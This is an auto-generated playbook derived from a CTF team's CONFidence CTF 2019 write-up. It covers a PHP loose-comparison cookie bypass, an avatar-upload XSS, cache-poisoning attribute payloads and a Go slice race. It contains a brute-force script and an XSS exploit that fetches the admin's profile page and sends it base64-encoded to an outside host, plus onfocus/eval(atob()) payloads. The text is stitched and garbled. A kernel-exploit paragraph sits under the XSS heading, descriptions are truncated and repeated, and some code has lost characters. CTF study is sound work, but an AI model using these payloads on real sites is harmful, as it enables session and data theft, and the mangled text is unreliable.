# CONFidence CTF 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-71E907118DC8FD06`
> Repository: balsn/ctf_writeup
> Original path: 20190317-confidencectf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190317-confidencectf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 20190317 Confidencectf
**Difficulty:** 

## Description

RB363 This challenge is a simple PHP code review challange. From the source code above, we need to find a hash could pass the comparison between $session_data['hash'] and MD5($cfg_pass) And, when one of the operand is a string and the other one is a number, the operator != in PHP would change string operand into to a number and the comparison performed numerically. e.g. var_dump(100 == "100abc"); // 100 == 100 -> true By this feature in PHP, we can try to input some number and bypass this comparison. Plus, I got a hint 0006464640640064000646464640006400640640646400 when I try to input something to test. From the hint, we know the string start with at most 3 continuous digit characters. There

## Concept

First I thought whether can do something with vm_mmap, because there was no checking for the arguments, but there were MAP_PRIVATE and ADDR_LIMIT_32BIT flags, so it seemed like nothing to do. After then, take a look at struct linux_binprm: loads = (load *)&buf->magic[ (p4fmt *)(bprm->buf).header_offset ];, and over reading memory by setting up load_count, therefore we can leak the content in struct linux_binprm. PoC:

## Objective

Reproduce the documented solution for CONFidence CTF 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- My admin panel
- My admin panel (command 2)
- My admin panel (command 3)
- Solution 1: XSS in SVG image

## Tools

python, pwntools, file

## Phases

### analysis: My admin panel

RB363 This challenge is a simple PHP code review challange. From the source code above, we need to find a hash could pass the comparison between $session_data['hash'] and MD5($cfg_pass) And, when one of the operand is a string and the other one is a number, the operator != in PHP would change string operand into to a number and the comparison performed numerically. e.g. var_dump(100 == "100abc"); // 100 == 100 -> true By this feature in PHP, we can try to input some number and bypass this compar

```php
<?php

include '../func.php';
include '../config.php';

if (!$_COOKIE['otadmin']) {
    exit("Not authenticated.\n");
}

if (!preg_match('/^{"hash": [0-9A-Z\"]+}$/', $_COOKIE['otadmin'])) {
    echo "COOKIE TAMPERING xD IM A SECURITY EXPERT\n";
    exit();
}

$session_data = json_decode($_COOKIE['otadmin'], true);

if ($session_data === NULL) { echo "COOKIE TAMPERING xD IM A SECURITY EXPERT\n"; exit(); }

if ($session_data['hash'] != strtoupper(MD5($cfg_pass))) {
    echo("I CAN EVEN GIVE YOU A HINT XD \n");

    for ($i = 0; i < strlen(MD5('xDdddddd')); i++) {
        echo(ord(MD5($cfg_pass)[$i]) & 0xC0);
    }
    exit("\n");
}

display_admin();
```

### analysis: My admin panel (command 2)

RB363 This challenge is a simple PHP code review challange. From the source code above, we need to find a hash could pass the comparison between $session_data['hash'] and MD5($cfg_pass) And, when one of the operand is a string and the other one is a number, the operator != in PHP would change string operand into to a number and the comparison performed numerically. e.g. var_dump(100 == "100abc"); // 100 == 100 -> true By this feature in PHP, we can try to input some number and bypass this compar

```python
#!/usr/bin/env python3
import sys
import requests

hint = "0006464640640064000646464640006400640640646400"
limit = 1000
url = "http://gameserver.zajebistyc.tf/admin/login.php"

for i in range(limit):
	cookies = dict(otadmin='{"hash": ' + str(i) + '}')
	sys.stdout.write('\rTesting value: ' + str(i) + ' of ' + str(limit))
	sys.stdout.flush()

	html = requests.get(url, cookies=cookies)
	if hint not in html.text: 
		break

print()
print()
print(html.text)
```

### analysis: My admin panel (command 3)

RB363 This challenge is a simple PHP code review challange. From the source code above, we need to find a hash could pass the comparison between $session_data['hash'] and MD5($cfg_pass) And, when one of the operand is a string and the other one is a number, the operator != in PHP would change string operand into to a number and the comparison performed numerically. e.g. var_dump(100 == "100abc"); // 100 == 100 -> true By this feature in PHP, we can try to input some number and bypass this compar

Documented artifact:
Congratulations! <REDACTED_FLAG>

### exploitation: Solution 1: XSS in SVG image

Based on the error page, the backend server is probably nginx + Flask(Python) + CloudFlare. In the profile page, we can upload an avatar to the server. The server will check if this file is an valid image, and the size has to be 100x100. I rename a valid PNG image to foo.html and uploaded it. However the HTTP content type is still image/png. The CloudFlare seems to overwrite the content-type based on the content. Note if the content type is image/png, sending this link to admin will not trigger

```python
#!/usr/bin/env python3
import requests, glob
import secrets
s = requests.session()
r = s.post('http://web50.zajebistyc.tf/login', data=dict(login='laiph6Ieroh4iema',password=<REDACTED_SECRET>'))
for f in glob.glob("file/*"):
    print(f)
    filename = secrets.token_urlsafe(16) + '.html'
    payload = open(f, 'rb').read()
    files = { 
        'avatar': (filename, payload)
    }   
    
    r = s.post('http://web50.zajebistyc.tf/profile/laiph6Ieroh4iema', files=files)
    if 'not a valid image' in r.text[:150]:
        print(r.text)
        continue
    if 'sorry, we only accept 100x100 images' in r.text[:150]:
        print(r.text)
        continue
    url = 'http://web50.zajebistyc.tf/avatar/62eee5152305547ff387eef08af028d340611ce15db259aeb714f6518328885b/'+filename
    print(url)
    r = s.get(url)
    print(r.headers['Content-Type'])
```

**Fallback:** if we upload a valid 100x100 image, but the CloudFlare fails to detect the content-type so that we can trigger the XSS payload? Since I don't know which library is used for determine the filetype and extract the size, I have to write a script to try all possible image format.

### exploitation: Solution 1: XSS in SVG image (command 2)

Based on the error page, the backend server is probably nginx + Flask(Python) + CloudFlare. In the profile page, we can upload an avatar to the server. The server will check if this file is an valid image, and the size has to be 100x100. I rename a valid PNG image to foo.html and uploaded it. However the HTTP content type is still image/png. The CloudFlare seems to overwrite the content-type based on the content. Note if the content type is image/png, sending this link to admin will not trigger

Documented artifact:
image/gif
image/jp2
image/jpeg
image/png
image/svg+xml
image/tiff
image/x-dpx
image/x-eps
image/x-exr
image/x-ms-bmp
image/x-pcx
image/x-portable-bitmap
image/x-portable-greymap
image/x-portable-pixmap
image/x-xpmi

**Fallback:** if we upload a valid 100x100 image, but the CloudFlare fails to detect the content-type so that we can trigger the XSS payload? Since I don't know which library is used for determine the filetype and extract the size, I have to write a script to try all possible image format.

### exploitation: Solution 1: XSS in SVG image (command 3)

Based on the error page, the backend server is probably nginx + Flask(Python) + CloudFlare. In the profile page, we can upload an avatar to the server. The server will check if this file is an valid image, and the size has to be 100x100. I rename a valid PNG image to foo.html and uploaded it. However the HTTP content type is still image/png. The CloudFlare seems to overwrite the content-type based on the content. Note if the content type is image/png, sending this link to admin will not trigger

```python
#!/usr/bin/env python3
import requests, glob
import secrets
s = requests.session()
r = s.post('http://web50.zajebistyc.tf/login', data=dict(login='laiph6Ieroh4iema',password=<REDACTED_SECRET>'))
filename = secrets.token_urlsafe(16) + '.html'
payload = '''

  
   
      fetch("http://web50.zajebistyc.tf/profile/admin").then(r => r.text()).then(t => fetch("//example.com/"+btoa(t)));
   

'''
files = {
    'avatar': (filename, payload)
}
r = s.post('http://web50.zajebistyc.tf/profile/laiph6Ieroh4iema', files=files)
if 'not a valid image' in r.text[:150]:
    print(r.text)
if 'sorry, we only accept 100x100 images' in r.text[:150]:
    print(r.text)
url = 'http://web50.zajebistyc.tf/avatar/62eee5152305547ff387eef08af028d340611ce15db259aeb714f6518328885b/'+filename
print(url)
r = s.get(url)
print(r.headers['Content-Type'])

# <REDACTED_FLAG>
```

**Fallback:** if we upload a valid 100x100 image, but the CloudFlare fails to detect the content-type so that we can trigger the XSS payload? Since I don't know which library is used for determine the filetype and extract the size, I have to write a script to try all possible image format.

### exploitation: Solution 2: Cache Poisoning

This approach is mentioned in the IRC channel after the competition ends. Thanks to organizers *Rev\*, *Shalom*. The payload is credited to *toob*. In fact, in the profile "edit" page, we can insert arbitrary HTML attribute in the shoe size selection HTML tag. Though it filters <>", it can easily be bypassed using backtick. Changing the shoe size to this will pop up an alert screen: We can use eval and atob to create a longer payload: However, the profile edit page can only be accessed by the us

Documented artifact:
shoe size:
30 autofocus onfocus=alert`xss`

HTML:

### exploitation: Solution 2: Cache Poisoning (command 2)

This approach is mentioned in the IRC channel after the competition ends. Thanks to organizers *Rev\*, *Shalom*. The payload is credited to *toob*. In fact, in the profile "edit" page, we can insert arbitrary HTML attribute in the shoe size selection HTML tag. Though it filters <>", it can easily be bypassed using backtick. Changing the shoe size to this will pop up an alert screen: We can use eval and atob to create a longer payload: However, the profile edit page can only be accessed by the us

Documented artifact:
0 autofocus onfocus=eval(atob(`AAAAA`))

### analysis: The Lottery

bookgin, sasdf In this challenge, we have the source code written in Go lang. In order to get flag, we have to achieve one of the two conditions. 1. isWinner(): Each tick (5 seconds) the service will sum up the account's ammount and a random number. If it's equal to 0x133700, you get the flag. 2. isMillionaire: If the sum of user's amount is more than a million, you get the flag. However, because the strict validation in the AddAmount(), it seems impossible to get the flag. What's worse, the ran

```go
superUser := s.lottery.IsWinner(name) || account.IsMillionaire()

func (a *Account) IsMillionaire() bool {
  sum := 0
  for _, a := range a.Amounts {
    sum += a
  }
  return sum >= 1000000                                                                                                
}

func (a *Account) AddAmount(amount int) error {
  if amount  99 {
    return errors.Wrapf(ErrInvalidData, "amount must be positive and less than %d: got '%d'", MaxAmount+1, amount)
  }
  if len(a.Amounts) >= 4 {
    return errors.Wrapf(ErrInvalidData, "reached maximum number of amounts (%d)", MaxAmountsLen)
  }
  a.Amounts = append(a.Amounts, amount)
  return nil
}

func (l *Lottery) evaluate() {
  l.mutex.Lock()
  defer l.mutex.Unlock()
  accounts := l.accounts
  l.winners = make(map[string]struct{})
  l.accounts = make(map[string]Account)
  for name, account := range accounts {
    amounts := append(account.Amounts, randInt(999913, 3700000))
    sum := 0
    for _, a := range amounts {
      sum += a
    } 
    if sum == 0x133700 {
      l.winners[name] = struct{}{}
    } 
  }                                                                                                                    
}
```

**Expected:** {"account":{"name":"TmkFbDtDIFyLjiCI","amounts":[99,99,99,2042896]},"flag":"<REDACTED_FLAG>"}

### analysis: The Lottery (command 2)

bookgin, sasdf In this challenge, we have the source code written in Go lang. In order to get flag, we have to achieve one of the two conditions. 1. isWinner(): Each tick (5 seconds) the service will sum up the account's ammount and a random number. If it's equal to 0x133700, you get the flag. 2. isMillionaire: If the sum of user's amount is more than a million, you get the flag. However, because the strict validation in the AddAmount(), it seems impossible to get the flag. What's worse, the ran

```go
package main

import (
    "sync"
    "fmt"
)

func Log(s []int) {
    fmt.Printf("len=%d cap=%d %v\n", len(s), cap(s), s)
}

func main() {
    x := make([]int, 0, 8)
    Log(x)

    wg := sync.WaitGroup{}
    wg.Add(2)
    go func() {
        defer wg.Done()
        y := append(x, 1,2)
        Log(y)
    }()
    go func() {
        defer wg.Done()
        z := append(x, 3,4)
        Log(z)
    }()
    wg.Wait()
}
```

**Expected:** {"account":{"name":"TmkFbDtDIFyLjiCI","amounts":[99,99,99,2042896]},"flag":"<REDACTED_FLAG>"}

### analysis: The Lottery (command 3)

bookgin, sasdf In this challenge, we have the source code written in Go lang. In order to get flag, we have to achieve one of the two conditions. 1. isWinner(): Each tick (5 seconds) the service will sum up the account's ammount and a random number. If it's equal to 0x133700, you get the flag. 2. isMillionaire: If the sum of user's amount is more than a million, you get the flag. However, because the strict validation in the AddAmount(), it seems impossible to get the flag. What's worse, the ran

Documented artifact:
len=0 cap=8 []
len=2 cap=8 [1 2]
len=2 cap=8 [1 2]

**Expected:** {"account":{"name":"TmkFbDtDIFyLjiCI","amounts":[99,99,99,2042896]},"flag":"<REDACTED_FLAG>"}

### analysis: p4fmt

yuawn, billy The files

Documented artifact:
.
├── bzImage
├── initramfs.cpio.gz
└── run.sh

## Failed Approaches / Negative Results

- RWlock: In the source code, when we use AccountAddAmount API, instead of a write lock, it uses a RLock (read lock). Thus it's possible to achieve race condition here. However I don't think it's useful.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190317-confidencectf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190317-confidencectf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
